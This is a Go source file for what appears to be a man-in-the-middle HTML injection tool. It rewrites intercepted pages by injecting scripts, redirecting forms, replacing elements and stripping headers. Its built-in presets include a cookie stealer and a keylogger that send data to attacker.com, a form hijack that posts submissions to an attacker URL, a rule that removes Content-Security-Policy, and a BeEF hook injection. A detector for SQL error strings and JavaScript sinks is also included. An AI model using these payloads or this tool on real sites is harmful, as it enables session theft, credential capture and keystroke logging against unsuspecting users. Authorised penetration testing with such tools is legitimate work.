// Package dom implements HTML DOM manipulation and injection capabilities.
package dom

import (
	"encoding/json"
	"fmt"
	"os"
	"regexp"
	"strings"
)

// RuleType identifies the type of DOM manipulation.
type RuleType string

const (
	RuleInjectScript   RuleType = "inject_script"
	RuleModifyForm     RuleType = "modify_form"
	RuleReplaceElement RuleType = "replace_element"
	RuleInjectCSS      RuleType = "inject_css"
	RuleStripHeader    RuleType = "strip_header"
)

// Action identifies the DOM action to perform.
type Action string

const (
	ActionInject        Action = "inject"
	ActionReplaceAction Action = "replace_action"
	ActionReplace       Action = "replace"
	ActionRemove        Action = "remove"
)

// Position identifies where to inject content.
type Position string

const (
	PositionHead   Position = "head"
	PositionStart  Position = "start"
	PositionBody   Position = "body"
	PositionAppend Position = "append"
)

// Rule represents a DOM manipulation rule.
type Rule struct {
	ID               int      `json:"id"`
	Name             string   `json:"name"`
	Description      string   `json:"description,omitempty"`
	RuleType         RuleType `json:"rule_type"`
	TargetURLPattern string   `json:"target_url_pattern,omitempty"`
	CSSSelector      string   `json:"css_selector,omitempty"`
	Action           Action   `json:"action"`
	Payload          string   `json:"payload"`
	Position         Position `json:"position"`
	Enabled          bool     `json:"enabled"`
}

// Modification records what was changed in the HTML.
type Modification struct {
	RuleName string `json:"rule"`
	RuleType string `json:"type"`
}

// ApplyResult holds the result of applying rules.
type ApplyResult struct {
	HTML          string         `json:"html"`
	Modifications []Modification `json:"modifications"`
}

// Preset represents a predefined DOM rule template.
type Preset struct {
	Name        string   `json:"name"`
	RuleType    RuleType `json:"rule_type"`
	Action      Action   `json:"action"`
	Payload     string   `json:"payload"`
	Position    Position `json:"position,omitempty"`
	Description string   `json:"description"`
}

// GetPresets returns all available preset rules.
func GetPresets() []Preset {
	return []Preset{
		{
			Name:        "XSS Test Injection",
			RuleType:    RuleInjectScript,
			Action:      ActionInject,
			Payload:     "alert(1)",
			Position:    PositionBody,
			Description: "Injects simple alert(1)",
		},
		{
			Name:        "Form Hijack",
			RuleType:    RuleModifyForm,
			Action:      ActionReplaceAction,
			Payload:     "http://attacker.com/log",
			Description: "Redirects all forms to attacker",
		},
		{
			Name:        "Cookie Stealer",
			RuleType:    RuleInjectScript,
			Action:      ActionInject,
			Payload:     "new Image().src='http://attacker.com/?c='+document.cookie",
			Position:    PositionBody,
			Description: "Exfiltrates cookies via image",
		},
		{
			Name:        "CSP Bypass",
			RuleType:    RuleStripHeader,
			Action:      ActionRemove,
			Payload:     "Content-Security-Policy",
			Description: "Removes CSP header",
		},
		{
			Name:        "Keylogger",
			RuleType:    RuleInjectScript,
			Action:      ActionInject,
			Payload:     "document.onkeypress = function(e) { new Image().src='http://attacker.com/k?k='+e.key; }",
			Position:    PositionBody,
			Description: "Simple keylogger",
		},
		{
			Name:        "BeEF Hook",
			RuleType:    RuleInjectScript,
			Action:      ActionInject,
			Payload:     "http://beef:3000/hook.js",
			Position:    PositionHead,
			Description: "Injects BeEF hook",
		},
	}
}

// ExecuteRule applies a single DOM rule to HTML content.
func ExecuteRule(htmlContent string, rule Rule) (string, bool) {
	modifiedHTML := htmlContent
	modified := false

	switch rule.RuleType {
	case RuleInjectScript:
		scriptTag := rule.Payload
		if !strings.HasPrefix(scriptTag, "<script") {
			if strings.HasPrefix(scriptTag, "http://") || strings.HasPrefix(scriptTag, "https://") {
				scriptTag = fmt.Sprintf(`<script src="%s"></script>`, scriptTag)
			} else {
				scriptTag = fmt.Sprintf("<script>%s</script>", scriptTag)
			}
		}

		switch rule.Position {
		case PositionHead:
			modifiedHTML = strings.Replace(htmlContent, "</head>", scriptTag+"</head>", 1)
		case PositionStart:
			bodyRe := regexp.MustCompile(`(?i)<body([^>]*)>`)
			modifiedHTML = bodyRe.ReplaceAllString(htmlContent, "<body$1>"+scriptTag)
		default: // body/append
			modifiedHTML = strings.Replace(htmlContent, "</body>", scriptTag+"</body>", 1)
		}
		modified = htmlContent != modifiedHTML

	case RuleModifyForm:
		if rule.Action == ActionReplaceAction {
			formRe := regexp.MustCompile(`(?i)<form([^>]*)action=["']([^"']*)["']([^>]*)>`)
			modifiedHTML = formRe.ReplaceAllStringFunc(htmlContent, func(match string) string {
				// Replace the action attribute
				actionRe := regexp.MustCompile(`(?i)action=["'][^"']*["']`)
				return actionRe.ReplaceAllString(match, fmt.Sprintf(`action="%s"`, rule.Payload))
			})
			modified = htmlContent != modifiedHTML
		}

	case RuleReplaceElement:
		sel := rule.CSSSelector
		var re *regexp.Regexp
		if strings.HasPrefix(sel, "#") {
			id := sel[1:]
			re = regexp.MustCompile(fmt.Sprintf(`(?is)<[a-z]+[^>]+id=["']%s["'][^>]*>.*?</[a-z]+>`, regexp.QuoteMeta(id)))
		} else if strings.HasPrefix(sel, ".") {
			cls := sel[1:]
			re = regexp.MustCompile(fmt.Sprintf(`(?is)<[a-z]+[^>]+class=["'][^"']*\b%s\b[^"']*["'][^>]*>.*?</[a-z]+>`, regexp.QuoteMeta(cls)))
		} else {
			re = regexp.MustCompile(fmt.Sprintf(`(?is)<%s(\s[^>]*)?>.*?</%s>`, regexp.QuoteMeta(sel), regexp.QuoteMeta(sel)))
		}
		modifiedHTML = re.ReplaceAllString(htmlContent, rule.Payload)
		modified = htmlContent != modifiedHTML

	case RuleInjectCSS:
		styleTag := fmt.Sprintf("<style>%s</style>", rule.Payload)
		modifiedHTML = strings.Replace(htmlContent, "</head>", styleTag+"</head>", 1)
		modified = htmlContent != modifiedHTML

	case RuleStripHeader:
		headerRe := regexp.MustCompile(fmt.Sprintf(`(?im)^%s:.*\r?\n`, regexp.QuoteMeta(rule.Payload)))
		modifiedHTML = headerRe.ReplaceAllString(htmlContent, "")
		modified = htmlContent != modifiedHTML
	}

	return modifiedHTML, modified
}

// ApplyRules applies all enabled rules to HTML content, optionally filtering by URL.
func ApplyRules(htmlContent string, url string, rules []Rule) ApplyResult {
	currentHTML := htmlContent
	var modifications []Modification

	for _, rule := range rules {
		if !rule.Enabled {
			continue
		}

		// Check URL pattern match
		if rule.TargetURLPattern != "" && url != "" {
			if !strings.Contains(url, rule.TargetURLPattern) {
				re, err := regexp.Compile(rule.TargetURLPattern)
				if err != nil || !re.MatchString(url) {
					continue
				}
			}
		}

		newHTML, modified := ExecuteRule(currentHTML, rule)
		if modified {
			currentHTML = newHTML
			modifications = append(modifications, Modification{
				RuleName: rule.Name,
				RuleType: string(rule.RuleType),
			})
		}
	}

	return ApplyResult{
		HTML:          currentHTML,
		Modifications: modifications,
	}
}

// DetectInjectionPoints finds potential injection points in a response body.
func DetectInjectionPoints(responseBody, targetURL string) []InjectionPoint {
	var points []InjectionPoint

	// Check URL parameters for reflection
	if targetURL != "" && strings.Contains(targetURL, "?") {
		idx := strings.Index(targetURL, "?")
		queryStr := targetURL[idx+1:]
		pairs := strings.Split(queryStr, "&")
		for _, pair := range pairs {
			parts := strings.SplitN(pair, "=", 2)
			if len(parts) == 2 {
				points = append(points, InjectionPoint{
					Type:       "reflected_param",
					Location:   "url",
					Parameter:  parts[0],
					Evidence:   parts[1],
					Confidence: "medium",
				})
			}
		}
	}

	if responseBody != "" {
		// HTML forms
		if strings.Contains(responseBody, "<form") {
			points = append(points, InjectionPoint{Type: "html_form", Location: "body", Confidence: "high"})
		}
		if strings.Contains(responseBody, "<input") {
			points = append(points, InjectionPoint{Type: "input_field", Location: "body", Confidence: "medium"})
		}
		if strings.Contains(responseBody, `type="hidden"`) {
			points = append(points, InjectionPoint{Type: "hidden_field", Location: "body", Confidence: "low"})
		}

		// Error patterns
		errorPatterns := []struct {
			Pattern string
			Type    string
		}{
			{"SQL syntax", "sql_error_mysql"},
			{"ORA-", "sql_error_oracle"},
			{"PostgreSQL query", "sql_error_postgres"},
			{"Microsoft OLE DB", "sql_error_mssql"},
			{"syntax error", "generic_error"},
		}
		for _, ep := range errorPatterns {
			if strings.Contains(responseBody, ep.Pattern) {
				points = append(points, InjectionPoint{
					Type:       ep.Type,
					Location:   "response",
					Evidence:   ep.Pattern,
					Confidence: "high",
				})
			}
		}

		// JavaScript sinks
		sinks := []string{"eval(", "innerHTML", "document.write", "setTimeout(", "setInterval("}
		for _, sink := range sinks {
			if strings.Contains(responseBody, sink) {
				points = append(points, InjectionPoint{
					Type:       "js_sink",
					Location:   "response",
					Parameter:  sink,
					Confidence: "medium",
				})
			}
		}
	}

	return points
}

type InjectionPoint struct {
	Type       string `json:"type"`
	Location   string `json:"location"`
	Parameter  string `json:"parameter,omitempty"`
	Evidence   string `json:"evidence,omitempty"`
	Confidence string `json:"confidence"`
}

func SaveRules(path string, rules []Rule) error {
	data, err := json.MarshalIndent(rules, "", "  ")
	if err != nil {
		return err
	}
	return os.WriteFile(path, data, 0644)
}

func LoadRules(path string) ([]Rule, error) {
	data, err := os.ReadFile(path)
	if err != nil {
		if os.IsNotExist(err) {
			return nil, nil
		}
		return nil, err
	}
	var rules []Rule
	if err := json.Unmarshal(data, &rules); err != nil {
		return nil, err
	}
	return rules, nil
}
